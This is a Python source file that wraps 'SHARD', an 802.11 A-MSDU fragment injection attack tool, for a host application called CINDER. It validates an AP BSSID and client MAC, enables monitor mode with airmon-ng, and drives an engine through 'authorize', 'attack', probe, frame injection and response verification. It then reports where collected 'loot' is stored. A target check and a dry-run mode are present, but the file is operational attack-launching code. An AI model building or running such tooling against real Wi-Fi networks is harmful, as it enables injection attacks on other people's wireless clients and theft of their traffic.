"""CINDER wrapper for SHARD (802.11 A-MSDU fragment injection test).

SPDX-License-Identifier: GPL-3.0-only

This is a separate GPLv3 program. CINDER invokes it as a payload subprocess; it
is not linked into the MIT-licensed CINDER application.
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
from pathlib import Path

import cinder_api as api

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

from sd import discovery  # noqa: E402
from sd.engine import Engine, atomic_write  # noqa: E402

MAC_RE = re.compile(r"^[0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}){5}$")
MODES = {"amsdu", "dns", "icmp"}


def _args() -> dict:
    try:
        value = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        return {}
    return value if isinstance(value, dict) else {}


def _run(argv: list[str], timeout: float = 25) -> subprocess.CompletedProcess:
    return subprocess.run(argv, capture_output=True, text=True, timeout=timeout,
                          errors="replace")


def _monitor_from_sysfs() -> str:
    try:
        names = sorted(p.name for p in Path("/sys/class/net").iterdir())
    except OSError:
        return ""
    for name in names:
        try:
            kind = int((Path("/sys/class/net") / name / "type").read_text().strip())
        except (OSError, ValueError):
            continue
        if kind == 803:
            return name
    return ""


def _usb_candidates() -> list[str]:
    try:
        names = sorted(p.name for p in Path("/sys/class/net").iterdir())
    except OSError:
        return []
    return [n for n in names
            if n.startswith("wlan") and n != "wlan0" and not n.endswith("mon")]


def _ensure_monitor(requested: str) -> tuple[str, str, str]:
    requested = requested.strip()
    if requested and requested.lower() != "auto":
        if _monitor_from_sysfs() == requested:
            return requested, "", ""
        return "", "", f"{requested} is not a radiotap monitor interface (ARPHRD 803)"
    found = _monitor_from_sysfs()
    if found:
        return found, "", ""
    for base in _usb_candidates():
        api.log(f"+ starting monitor mode on {base}")
        try:
            proc = _run(["airmon-ng", "start", base], timeout=30)
        except (OSError, subprocess.TimeoutExpired) as exc:
            api.log(f"!airmon-ng: {exc}")
            continue
        for line in (proc.stdout + "\n" + proc.stderr).splitlines():
            if line.strip():
                api.log("  " + line.strip())
        found = _monitor_from_sysfs()
        if found:
            return found, base, ""
    return "", "", ("no monitor interface found. Plug the AWUS036ACS in, then run "
                    "airmon-ng start wlan1 (the internal wlan0 cannot monitor)")


def _emit(engine: Engine, seen: list[str]) -> None:
    logs = engine.state.get("logs") or []
    for line in logs[len(seen):]:
        api.log(line)
    seen[:] = logs


def main() -> int:
    args = _args()
    requested = str(args.get("iface", "auto")).strip() or "auto"
    bssid = str(args.get("bssid", "")).strip().lower()
    client = str(args.get("client", "")).strip().lower()
    mode = str(args.get("mode", "amsdu")).strip().lower()
    if not MAC_RE.match(bssid):
        api.log("!enter a valid AP BSSID")
        return 2
    if not MAC_RE.match(client):
        api.log("!enter a valid client MAC")
        return 2
    if mode not in MODES:
        api.log("!mode must be amsdu, dns or icmp")
        return 2
    try:
        channel = int(str(args.get("channel", "6")).strip())
    except ValueError:
        api.log("!channel must be a whole number")
        return 2
    verify = str(args.get("verify", "yes")).strip().lower() in ("yes", "y", "true", "1", "on")
    target = {"bssid": bssid, "client": client, "channel": channel,
              "ssid": "", "security": "WPA2"}
    ok, reason = discovery.is_injectable_target(target)
    if not ok:
        api.log("!target blocked: " + reason)
        return 2

    if api.dry_run():
        api.log(f"dry-run: would inject {mode} to {client} via {bssid} "
                f"on channel {channel}; no frame sent")
        return 0

    mon, created_from, error = _ensure_monitor(requested)
    if not mon:
        api.log("!" + error)
        return 3
    api.log(f"+ monitor interface {mon}")

    data = api.data_dir()
    engine = Engine(state_path=str(data / "shard-state.json"),
                    cmd_path=str(data / "shard-cmd.jsonl"),
                    loot=str(data), iface=mon, sim=False)
    seen: list[str] = []
    try:
        engine.handle({"cmd": "authorize"})
        engine.state["targets"] = [target]
        engine.select(0)
        engine.handle({"cmd": "attack", "mode": mode})
        engine.probe()
        _emit(engine, seen)
        if not engine.state.get("probe", {}).get("os_ok"):
            api.log("!raw injection probe failed")
            atomic_write(engine.state_path, engine.state)
            return 3
        engine.handle({"cmd": "inject"})
        _emit(engine, seen)
        if not engine.state.get("inject_count"):
            api.log("!injection failed: " + str(engine.state.get("error", "")))
            atomic_write(engine.state_path, engine.state)
            return 4
        if verify:
            api.log("+ verifying for a client response (4s)")
            engine.verify()
            _emit(engine, seen)
        atomic_write(engine.state_path, engine.state)
        api.log(f"+ injected {engine.state.get('inject_count', 0)} frame(s); "
                f"verified={bool(engine.state.get('verified'))}")
        api.log(f"# loot is in {data}")
        return 0
    finally:
        if created_from:
            try:
                _run(["airmon-ng", "stop", mon], timeout=25)
                _run(["ip", "link", "set", created_from, "up"], timeout=10)
                api.log(f"+ restored {created_from}")
            except (OSError, subprocess.TimeoutExpired):
                pass


if __name__ == "__main__":
    raise SystemExit(main())
